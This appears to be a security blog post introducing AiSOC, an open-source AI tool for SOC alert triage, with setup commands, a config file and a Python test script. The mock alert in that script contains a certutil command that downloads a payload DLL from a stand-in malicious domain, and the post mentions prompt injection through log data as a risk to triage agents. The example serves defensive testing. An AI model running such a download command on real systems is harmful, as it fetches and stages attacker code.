---
title: 'Exploring AiSOC: The Open-Source AI Security Operations Center for Autonomous Alert Triage'
subtitle: How a local-first AI SOC platform correlates noisy telemetry, automates MITRE ATT&CK triage, and keeps a replayable decision ledger.
summary: Security Operations Centers are drowning in log noise and false positives. Discover AiSOC, an open-source AI-powered SOC tool that executes autonomous alert triage, MITRE ATT&CK mapping, and transparent decision logging without exposing your telemetry to third-party clouds.
slot: 3
slot_category: tools_ai_kali
projects: []
date: '2026-12-21T20:21:17Z'
lastmod: '2026-12-21T20:21:17Z'
draft: false
featured: false
backlinks: true
commentable: true
pager: true
show_related: true
image:
  caption: 'Image credit: [**SecureWithSiva**](featured.png)'
  focal_point: ''
  placement: 2
  preview_only: false
authors:
- admin
tags:
- CyberSecurity
- AiSOC
- AISecurity
- BlueTeam
- SecOps
- KaliLinux
categories:
- CyberSecurity
- CloudSecurity
---

Security Operations Centers (SOCs) around the globe are facing an acute operational crisis: alert fatigue. Modern enterprise environments generate tens of thousands of security alerts daily across EDRs, Web Application Firewalls, cloud audit logs, and identity providers. Triaging each alert manually is impossible, leading to missed breaches and analyst burnout. While enterprise AI solutions promise relief, sending sensitive network telemetry and raw system logs to external third-party cloud APIs poses severe data privacy and compliance risks.

Enter **AiSOC** (recently trending on GitHub under `beenuar/AiSOC`), an open-source, self-hostable AI Security Operations Center platform. AiSOC bridges the gap between automated speed and privacy by providing local-first, LLM-powered alert triage, automated MITRE ATT&CK investigation mapping, and a fully replayable decision ledger for every step taken by its autonomous agents.

### Why SecOps Is Pivoting to Open-Source AI Triage

Traditional Security Orchestration, Automation, and Response (SOAR) platforms rely heavily on brittle, hardcoded playbook scripts (`if-this-then-that`). When an attacker slightly alters their tactics—such as changing a command-line flag or abusing a legitimate binary—rigid SOAR playbooks frequently fail or flood analysts with false positives.

AiSOC fundamentally changes this approach:
- **Alert Fusion & Contextualization:** Instead of evaluating isolated logs, AiSOC groups related security events across endpoints, network traffic, and cloud identity into unified incident streams.
- **Local LLM Execution:** AiSOC requires zero external API keys. It can run entirely on local inference engines like Ollama or vLLM, ensuring your sensitive infrastructure telemetry never leaves your controlled network boundary.
- **MITRE ATT&CK Mapping:** Autonomous agents evaluate event chains against established threat intelligence frameworks to determine true intent and severity.
- **Replayable Decision Ledger:** Every reasoning step, tool call, and decision made by the AI agent is recorded in an immutable ledger. Security team leads can step backward and forward through the agent's logic to verify why an alert was escalated or closed.
- **MCP Server Integration:** Ships with native Model Context Protocol (MCP) support, allowing developers and analysts to query security investigations directly from tools like Claude Code, Cursor, and Continue.

### What Actually Happened Under the Hood

When an alert hits AiSOC, the platform passes the raw payload through a multi-stage pipeline:

1. **Ingestion & Normalization:** Telemetry from Sysmon, Wazuh, Elastic, or cloud audit logs is converted into standardized JSON events.
2. **Alert Fusion Engine:** Graph-based correlation links disparate logs (e.g., a suspicious login from IP `192.168.1.50` followed by a PowerShell execution 30 seconds later) into a single investigation object.
3. **Agentic Reasoner:** An autonomous agent prompts a local LLM with the unified context and available tool endpoints (e.g., IP reputation lookup, DNS query history, process tree inspection).
4. **Investigation Ledger:** As the agent queries tools and reaches conclusions, each state transition is signed and stored in the decision ledger.

### Installing and Setup: Quickstart Guide

Deploying AiSOC on a Linux system (such as Kali Linux or an Ubuntu SOC gateway server) takes just a few commands using Docker and Ollama for zero-cloud dependency.

#### 1. Quickstart Deployment with Local Ollama

```bash
# Clone the official repository
git clone https://github.com/beenuar/AiSOC.git
cd AiSOC

# Start the AiSOC stack alongside local Ollama LLM provider
docker-compose --profile local-llm up -d

# Pull a lightweight cyber-focused model (e.g., Qwen-2.5-14B)
docker exec -it aisoc-ollama ollama pull qwen2.5:14b
```

#### 2. Configuring the Ingestion Webhook and MCP Integration

Below is an example configuration (`config.yaml`) defining a local ingestion endpoint and enabling the Model Context Protocol (MCP) server for analyst IDEs:

```yaml
version: "1.0"
server:
  host: "0.0.0.0"
  port: 8080
  mcp_enabled: true

llm_provider:
  type: "ollama"
  base_url: "http://localhost:11434"
  model: "qwen2.5:14b"
  temperature: 0.1

triage:
  auto_close_confidence: 0.92
  escalate_confidence: 0.70
  ledger_path: "./storage/decision_ledger.json"
```

#### 3. Simulating an Ingested Security Alert via Python

To test AiSOC's automated triage engine, you can stream a raw security event payload (e.g., Sysmon Event ID 1 - Process Creation) to the AiSOC webhook:

```python
import json
import requests

# Mock Sysmon alert payload showing living-off-the-land binary abuse
alert_payload = {
    "source": "wazuh-edr",
    "event_id": 1,
    "timestamp": "2026-12-22T04:15:00Z",
    "hostname": "prod-web-01",
    "user": "www-data",
    "process_name": "certutil.exe",
    "command_line": "certutil.exe -urlcache -split -f http://malicious-domain.com/payload.dll payload.dll",
    "parent_process": "cmd.exe"
}

headers = {"Content-Type": "application/json", "X-AiSOC-Key": "local-dev-key"}
response = requests.post("http://localhost:8080/api/v1/alerts/ingest", json=alert_payload, headers=headers)

print(f"Status Code: {response.status_code}")
print("Response:", response.json())
```

When this alert is ingested, AiSOC's agent automatically detects the abuse of `certutil.exe` for file download (MITRE ATT&CK Technique T1105 - Ingress Tool Transfer), queries local DNS logs for `malicious-domain.com`, updates the decision ledger, and generates an actionable alert summary for the blue team.

### How to Protect Your SOC and Use AI Responsibly

While AI-driven SOC platforms eliminate repetitive tier-1 tasks, security leaders must implement strong guardrails:

1. **Enforce Human-in-the-Loop for High-Impact Actions:** Never allow an autonomous AI agent to automatically terminate production workloads or execute global Active Directory bans without human approval. Use AiSOC for triage and recommendation, requiring human sign-off for destructive remediation.
2. **Audit the Decision Ledger Regularly:** Regularly review the decision logs to detect potential model hallucinations, prompt injection vulnerabilities (e.g., if an attacker embeds instructions in syslog data to bypass triage), or biased scoring.
3. **Isolate LLM Infrastructure:** Ensure your local LLM containers run in isolated network segments without direct internet access to prevent accidental data exfiltration during tool calls.

### Key Takeaways

- **Open-Source & Local-First:** AiSOC (`beenuar/AiSOC`) delivers enterprise-grade AI triage without exposing sensitive security telemetry to third-party APIs.
- **Transparent Decision Ledger:** Unlike opaque black-box AI tools, AiSOC maintains a step-by-step, replayable audit trail for every investigation.
- **MITRE ATT&CK & MCP Native:** Built ground-up for SecOps with native support for MITRE classification and Model Context Protocol (MCP) integration with Claude Code and Cursor.

### References

- [GitHub: beenuar/AiSOC Repository](https://github.com/beenuar/AiSOC)
- [SecureWithSiva Security Blog](https://securewithsiva.website/)

{{% callout note %}}
**Note:** This article is for educational and defensive cybersecurity awareness purposes only. Stay updated at [SecureWithSiva](https://securewithsiva.website/).
{{% /callout %}}
